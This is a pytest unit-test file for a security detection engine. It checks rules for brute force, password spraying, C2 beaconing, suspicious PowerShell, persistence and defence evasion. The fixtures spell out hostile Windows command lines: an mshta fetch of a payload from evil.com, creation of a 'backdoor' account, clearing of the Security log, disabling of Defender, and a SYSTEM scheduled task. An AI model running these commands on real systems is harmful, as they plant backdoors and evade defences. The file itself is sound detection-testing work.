"""Unit tests for SentinelForge detection rules (ported from SentinelForge).

Runs without PostgreSQL — uses only the detection engine base classes.
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

import pytest

from tacticfoundry.sentinelforge_engine.base import (
    DetectionResult,
    Evidence,
    Severity,
)
from tacticfoundry.sentinelforge_engine.normalizer import (
    AuthenticationInfo,
    NetworkInfo,
    NormalizedEvent,
    ProcessInfo,
    normalize,
)
from tacticfoundry.sentinelforge_engine.rules import (
    AutomatedDiscoveryBurstRule,
    C2BeaconRule,
    DisableDefenderRule,
    EventLogClearingRule,
    FailedLoginBurstRule,
    LolbinProxyExecutionRule,
    LocalAccountCreationRule,
    PasswordSprayRule,
    ScheduledTaskRule,
    SuspiciousPowerShellRule,
    SuspiciousProcessTreeRule,
    WindowsCommandShellRule,
)


def _make_event(
    event_id: str,
    event_type: str | None = None,
    timestamp: str | None = None,
    user: str | None = None,
    host: str | None = None,
    source: str = "json",
    raw: dict | None = None,
    process_name: str | None = None,
    process_path: str | None = None,
    command_line: str | None = None,
    pid: int | None = None,
    ppid: int | None = None,
    auth_outcome: str | None = None,
    auth_username: str | None = None,
    auth_method: str | None = None,
    auth_source_address: str | None = None,
    network_remote_address: str | None = None,
    network_remote_port: int | None = None,
    network_protocol: str | None = None,
    network_direction: str | None = None,
    network_local_address: str | None = None,
    network_local_port: int | None = None,
) -> NormalizedEvent:
    """Build a NormalizedEvent with the given fields."""
    process = None
    if process_name or process_path or command_line or pid or ppid:
        process = ProcessInfo(
            pid=pid,
            ppid=ppid,
            name=process_name,
            path=process_path,
            command_line=command_line,
        )

    network = None
    if any(
        v is not None
        for v in (
            network_remote_address,
            network_remote_port,
            network_protocol,
            network_direction,
            network_local_address,
            network_local_port,
        )
    ):
        network = NetworkInfo  # type: ignore[assignment]

    auth = None
    if any(v is not None for v in (auth_outcome, auth_username, auth_method, auth_source_address)):
        auth = AuthenticationInfo(
            outcome=auth_outcome,
            method=auth_method,
            username=auth_username,
            source_address=auth_source_address,
        )

    if network is not None:
        network = NetworkInfo(
            direction=network_direction,
            local_address=network_local_address,
            remote_address=network_remote_address,
            local_port=network_local_port,
            remote_port=network_remote_port,
            protocol=network_protocol,
        )

    return NormalizedEvent(
        event_id=event_id,
        source=source,
        raw=raw or {},
        timestamp=timestamp,
        event_type=event_type,
        user=user,
        host=host,
        process=process,
        network=network,
        authentication=auth,
    )


# ---------------------------------------------------------------------------
# FailedLoginBurstRule
# ---------------------------------------------------------------------------


class TestFailedLoginBurstRule:
    def test_detects_burst(self):
        rule = FailedLoginBurstRule()
        rule.threshold = 3
        rule.window_seconds = 300

        now = datetime.now(UTC)
        events = [
            _make_event(
                event_id=f"evt-{i}",
                timestamp=now.isoformat(),
                host="host-1",
                auth_outcome="failure",
                auth_username="admin",
                auth_source_address="10.0.0.1",
            )
            for i in range(5)
        ]

        results = rule.evaluate(events)
        assert len(results) >= 1
        assert results[0].rule_id == "sentinelforge.detection.failed_login_burst"
        assert results[0].severity == Severity.HIGH
        assert len(results[0].evidence) >= 3

    def test_single_failure_no_alert(self):
        rule = FailedLoginBurstRule()
        rule.threshold = 5

        events = [
            _make_event(
                event_id="evt-1",
                timestamp=datetime.now(UTC).isoformat(),
                host="host-1",
                auth_outcome="failure",
                auth_username="admin",
                auth_source_address="10.0.0.1",
            )
        ]

        results = rule.evaluate(events)
        assert len(results) == 0

    def test_successful_login_not_counted(self):
        rule = FailedLoginBurstRule()
        rule.threshold = 3

        events = [
            _make_event(
                event_id=f"evt-{i}",
                timestamp=datetime.now(UTC).isoformat(),
                host="host-1",
                auth_outcome="success",
                auth_username="admin",
                auth_source_address="10.0.0.1",
            )
            for i in range(5)
        ]

        results = rule.evaluate(events)
        assert len(results) == 0


# ---------------------------------------------------------------------------
# SuspiciousPowerShellRule
# ---------------------------------------------------------------------------


class TestSuspiciousPowerShellRule:
    def test_encoded_command_triggers(self):
        rule = SuspiciousPowerShellRule()
        rule.threshold = 4

        event = _make_event(
            event_id="evt-1",
            host="host-1",
            process_name="powershell.exe",
            process_path="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            command_line='powershell.exe -EncodedCommand aGVsbG8gd29ybGQ=',
        )

        results = rule.evaluate([event])
        assert len(results) == 1
        assert results[0].rule_id == "sentinelforge.detection.suspicious_powershell"

    def test_normal_powershell_no_alert(self):
        rule = SuspiciousPowerShellRule()
        rule.threshold = 4

        event = _make_event(
            event_id="evt-1",
            host="host-1",
            process_name="powershell.exe",
            command_line="powershell.exe -Command Get-Process",
        )

        results = rule.evaluate([event])
        assert len(results) == 0

    def test_non_powershell_process_no_alert(self):
        rule = SuspiciousPowerShellRule()

        event = _make_event(
            event_id="evt-1",
            host="host-1",
            process_name="notepad.exe",
            command_line="notepad.exe -EncodedCommand test",
        )

        results = rule.evaluate([event])
        assert len(results) == 0


# ---------------------------------------------------------------------------
# WindowsCommandShellRule
# ---------------------------------------------------------------------------


class TestWindowsCommandShellRule:
    def test_suspicious_parent_triggers(self):
        rule = WindowsCommandShellRule()

        events = [
            _make_event(
                event_id="evt-parent",
                event_type="process.create",
                host="host-1",
                process_name="winword.exe",
                command_line="winword.exe",
                pid=100,
            ),
            _make_event(
                event_id="evt-child",
                event_type="process.create",
                host="host-1",
                process_name="cmd.exe",
                command_line="cmd.exe /c whoami",
                pid=200,
                ppid=100,
            ),
        ]

        results = rule.evaluate(events)
        assert len(results) == 1
        assert results[0].rule_id == "sentinelforge.detection.windows_command_shell"
        assert len(results[0].evidence) == 2  # parent + child

    def test_normal_cmd_no_alert(self):
        rule = WindowsCommandShellRule()

        event = _make_event(
            event_id="evt-1",
            event_type="process.create",
            host="host-1",
            process_name="cmd.exe",
            command_line="cmd.exe /c dir",
            pid=200,
        )

        results = rule.evaluate([event])
        assert len(results) == 0


# ---------------------------------------------------------------------------
# SuspiciousProcessTreeRule
# ---------------------------------------------------------------------------


class TestSuspiciousProcessTreeRule:
    def test_office_spawns_powershell(self):
        rule = SuspiciousProcessTreeRule()

        events = [
            _make_event(
                event_id="evt-parent",
                event_type="process.create",
                host="host-1",
                user="user-1",
                process_name="WINWORD.EXE",
                command_line="WINWORD.EXE",
                pid=100,
            ),
            _make_event(
                event_id="evt-child",
                event_type="process.create",
                host="host-1",
                user="user-1",
                process_name="powershell.exe",
                command_line="powershell.exe -EncodedCommand test",
                pid=200,
                ppid=100,
            ),
        ]

        results = rule.evaluate(events)
        assert len(results) == 1
        assert results[0].rule_id == "sentinelforge.detection.suspicious_processtree"

    def test_normal_process_relationship_no_alert(self):
        rule = SuspiciousProcessTreeRule()

        event = _make_event(
            event_id="evt-1",
            event_type="process.create",
            host="host-1",
            process_name="explorer.exe",
            command_line="explorer.exe",
            pid=200,
            ppid=100,
        )

        results = rule.evaluate([event])
        assert len(results) == 0


# ---------------------------------------------------------------------------
# C2BeaconRule
# ---------------------------------------------------------------------------


class TestC2BeaconRule:
    def test_regular_intervals_detect(self):
        rule = C2BeaconRule()
        rule.min_connections = 6

        base = datetime.now(UTC)
        events = []
        for i in range(6):
            ts = base.replace(minute=base.minute + i)
            events.append(
                _make_event(
                    event_id=f"evt-{i}",
                    event_type="network.connection",
                    host="host-1",
                    timestamp=ts.isoformat(),
                    network_remote_address="203.0.113.45",
                    network_remote_port=4433,
                    network_protocol="https",
                    process_name="powershell.exe",
                )
            )

        results = rule.evaluate(events)
        assert len(results) == 1
        assert results[0].rule_id == "sentinelforge.detection.c2_beacon"

    def test_irregular_intervals_no_alert(self):
        rule = C2BeaconRule()
        rule.min_connections = 6

        base = datetime.now(UTC)
        # Irregular intervals: 1s, 60s, 5s, 300s, 2s — highly variable
        intervals = [1, 60, 5, 300, 2]
        events = []
        ts = base
        for i in range(6):
            events.append(
                _make_event(
                    event_id=f"evt-{i}",
                    event_type="network.connection",
                    host="host-1",
                    timestamp=ts.isoformat(),
                    network_remote_address="203.0.113.45",
                    network_remote_port=443,
                    network_protocol="https",
                )
            )
            from datetime import timedelta
            ts = ts + timedelta(seconds=intervals[i] if i < len(intervals) else 1)

        results = rule.evaluate(events)
        assert len(results) == 0


# ---------------------------------------------------------------------------
# ScheduledTaskRule
# ---------------------------------------------------------------------------


class TestScheduledTaskRule:
    def test_suspicious_schtasks_triggers(self):
        rule = ScheduledTaskRule()

        event = _make_event(
            event_id="evt-1",
            event_type="process.create",
            host="host-1",
            process_name="schtasks.exe",
            command_line='schtasks /create /tn "EvilTask" /tr "powershell.exe -enc test" /sc ONLOGON /RU SYSTEM',
            pid=200,
        )

        results = rule.evaluate([event])
        assert len(results) == 1
        assert results[0].rule_id == "sentinelforge.detection.scheduled_task"

    def test_normal_schtasks_no_alert(self):
        rule = ScheduledTaskRule()

        event = _make_event(
            event_id="evt-1",
            event_type="process.create",
            host="host-1",
            process_name="schtasks.exe",
            command_line='schtasks /query /tn "MyTask"',
            pid=200,
        )

        results = rule.evaluate([event])
        assert len(results) == 0


# ---------------------------------------------------------------------------
# LocalAccountCreationRule
# ---------------------------------------------------------------------------


class TestLocalAccountCreationRule:
    def test_net_user_add_triggers(self):
        rule = LocalAccountCreationRule()

        event = _make_event(
            event_id="evt-1",
            event_type="process.create",
            host="host-1",
            process_name="net.exe",
            command_line='net user backdoor Password123 /add',
            pid=200,
        )

        results = rule.evaluate([event])
        assert len(results) == 1
        assert results[0].rule_id == "sentinelforge.detection.local_account_creation"

    def test_normal_net_command_no_alert(self):
        rule = LocalAccountCreationRule()

        event = _make_event(
            event_id="evt-1",
            event_type="process.create",
            host="host-1",
            process_name="net.exe",
            command_line="net use",
            pid=200,
        )

        results = rule.evaluate([event])
        assert len(results) == 0


# ---------------------------------------------------------------------------
# EventLogClearingRule
# ---------------------------------------------------------------------------


class TestEventLogClearingRule:
    def test_wevtutil_clear_triggers(self):
        rule = EventLogClearingRule()

        event = _make_event(
            event_id="evt-1",
            event_type="process.create",
            host="host-1",
            process_name="wevtutil.exe",
            command_line="wevtutil cl Security",
            pid=200,
        )

        results = rule.evaluate([event])
        assert len(results) == 1
        assert results[0].rule_id == "sentinelforge.detection.event_log_clearing"

    def test_non_clear_command_no_alert(self):
        rule = EventLogClearingRule()

        event = _make_event(
            event_id="evt-1",
            event_type="process.create",
            host="host-1",
            process_name="wevtutil.exe",
            command_line="wevtutil el",
            pid=200,
        )

        results = rule.evaluate([event])
        assert len(results) == 0


# ---------------------------------------------------------------------------
# DisableDefenderRule
# ---------------------------------------------------------------------------


class TestDisableDefenderRule:
    def test_set_mppreference_disable_triggers(self):
        rule = DisableDefenderRule()

        event = _make_event(
            event_id="evt-1",
            event_type="process.create",
            host="host-1",
            process_name="powershell.exe",
            command_line='Set-MpPreference -DisableRealtimeMonitoring $true',
            pid=200,
        )

        results = rule.evaluate([event])
        assert len(results) == 1
        assert results[0].rule_id == "sentinelforge.detection.disable_defender"

    def test_sc_stop_defender_triggers(self):
        rule = DisableDefenderRule()

        event = _make_event(
            event_id="evt-1",
            event_type="process.create",
            host="host-1",
            process_name="sc.exe",
            command_line='sc stop WinDefend',
            pid=200,
        )

        results = rule.evaluate([event])
        assert len(results) == 1


# ---------------------------------------------------------------------------
# LolbinProxyExecutionRule
# ---------------------------------------------------------------------------


class TestLolbinProxyExecutionRule:
    def test_mshta_triggers(self):
        rule = LolbinProxyExecutionRule()

        event = _make_event(
            event_id="evt-1",
            event_type="process.create",
            host="host-1",
            process_name="mshta.exe",
            command_line="mshta.exe http://evil.com/payload.hta",
            pid=200,
        )

        results = rule.evaluate([event])
        assert len(results) == 1
        assert results[0].rule_id == "sentinelforge.detection.lolbin_proxy_execution"

    def test_notepad_no_alert(self):
        rule = LolbinProxyExecutionRule()

        event = _make_event(
            event_id="evt-1",
            event_type="process.create",
            host="host-1",
            process_name="notepad.exe",
            command_line="notepad.exe",
            pid=200,
        )

        results = rule.evaluate([event])
        assert len(results) == 0


# ---------------------------------------------------------------------------
# AutomatedDiscoveryBurstRule
# ---------------------------------------------------------------------------


class TestAutomatedDiscoveryBurstRule:
    def test_discovery_burst_triggers(self):
        rule = AutomatedDiscoveryBurstRule()
        rule.min_distinct_commands = 3

        commands = ["whoami", "hostname", "ipconfig", "netstat", "systeminfo"]
        events = []
        for i, cmd in enumerate(commands):
            events.append(
                _make_event(
                    event_id=f"evt-{i}",
                    event_type="process.create",
                    host="host-1",
                    user="user-1",
                    process_name="cmd.exe",
                    command_line=f"cmd.exe /c {cmd}",
                    pid=100 + i,
                )
            )

        results = rule.evaluate(events)
        assert len(results) == 1
        assert results[0].rule_id == "sentinelforge.detection.automated_discovery_burst"

    def test_below_threshold_no_alert(self):
        rule = AutomatedDiscoveryBurstRule()
        rule.min_distinct_commands = 5

        events = [
            _make_event(
                event_id=f"evt-{i}",
                event_type="process.create",
                host="host-1",
                process_name="cmd.exe",
                command_line=f"cmd.exe /c whoami",
                pid=100 + i,
            )
            for i in range(3)
        ]

        results = rule.evaluate(events)
        assert len(results) == 0


# ---------------------------------------------------------------------------
# PasswordSprayRule
# ---------------------------------------------------------------------------


class TestPasswordSprayRule:
    def test_password_spray_triggers(self):
        rule = PasswordSprayRule()
        rule.min_distinct_usernames = 3

        events = []
        for i in range(5):
            events.append(
                _make_event(
                    event_id=f"evt-{i}",
                    event_type="auth.login.failure",
                    host="host-1",
                    timestamp=datetime.now(UTC).isoformat(),
                    auth_outcome="failure",
                    auth_username=f"user{i}",
                    auth_source_address="10.0.0.1",
                )
            )

        results = rule.evaluate(events)
        assert len(results) == 1
        assert results[0].rule_id == "sentinelforge.detection.password_spray"

    def test_single_username_no_alert(self):
        rule = PasswordSprayRule()
        rule.min_distinct_usernames = 5

        events = [
            _make_event(
                event_id=f"evt-{i}",
                event_type="auth.login.failure",
                host="host-1",
                timestamp=datetime.now(UTC).isoformat(),
                auth_outcome="failure",
                auth_username="admin",
                auth_source_address="10.0.0.1",
            )
            for i in range(5)
        ]

        results = rule.evaluate(events)
        assert len(results) == 0


# ---------------------------------------------------------------------------
# Evidence traceability
# ---------------------------------------------------------------------------


class TestEvidenceTraceability:
    def test_evidence_preserves_raw_event(self):
        """Evidence must contain the verbatim raw event payload."""
        rule = FailedLoginBurstRule()
        rule.threshold = 3

        raw_payload = {"custom_field": "sensitive_data", "event_type": "auth.login.failure"}
        now = datetime.now(UTC)
        events = [
            _make_event(
                event_id=f"evt-{i}",
                timestamp=now.isoformat(),
                host="host-1",
                auth_outcome="failure",
                auth_username="admin",
                auth_source_address="10.0.0.1",
                raw=dict(raw_payload),
            )
            for i in range(3)
        ]

        results = rule.evaluate(events)
        assert len(results) == 1
        for ev in results[0].evidence:
            assert ev.raw == raw_payload
            assert ev.event_id.startswith("evt-")

    def test_detection_result_has_unique_id(self):
        rule = FailedLoginBurstRule()
        rule.threshold = 3

        now = datetime.now(UTC)
        events = [
            _make_event(
                event_id=f"evt-{i}",
                timestamp=now.isoformat(),
                host="host-1",
                auth_outcome="failure",
                auth_username="admin",
                auth_source_address="10.0.0.1",
            )
            for i in range(3)
        ]

        results1 = rule.evaluate(events)
        results2 = rule.evaluate(events)
        assert results1[0].detection_id != results2[0].detection_id


# ---------------------------------------------------------------------------
# MITRE metadata
# ---------------------------------------------------------------------------


class TestMITREMetadata:
    def test_all_rules_have_mitre_mapping(self):
        """Every registered rule should have MITRE ATT&CK metadata."""
        from tacticfoundry.sentinelforge_engine import SentinelForgeRuleRegistry

        registry = SentinelForgeRuleRegistry()
        for rule in registry.all():
            meta = rule.metadata
            assert "mitre_attack_technique" in meta, f"{rule.rule_id} missing technique"
            assert "mitre_attack_tactic" in meta, f"{rule.rule_id} missing tactic"
            assert "mitre_attack_tactic_id" in meta, f"{rule.rule_id} missing tactic ID"
            assert "mitre_attack_mapping_confidence" in meta
            assert "mitre_attack_mapping_rationale" in meta
            assert "mitre_attack_catalogue_version" in meta

    def test_failed_login_burst_mitre(self):
        rule = FailedLoginBurstRule()
        meta = rule.metadata
        assert meta["mitre_attack_technique"] == "T1110"
        assert meta["mitre_attack_subtechnique"] == "T1110.001"
        assert meta["mitre_attack_tactic_id"] == "TA0006"

    def test_powershell_mitre(self):
        rule = SuspiciousPowerShellRule()
        meta = rule.metadata
        assert meta["mitre_attack_technique"] == "T1059.001"
        assert meta["mitre_attack_tactic_id"] == "TA0002"
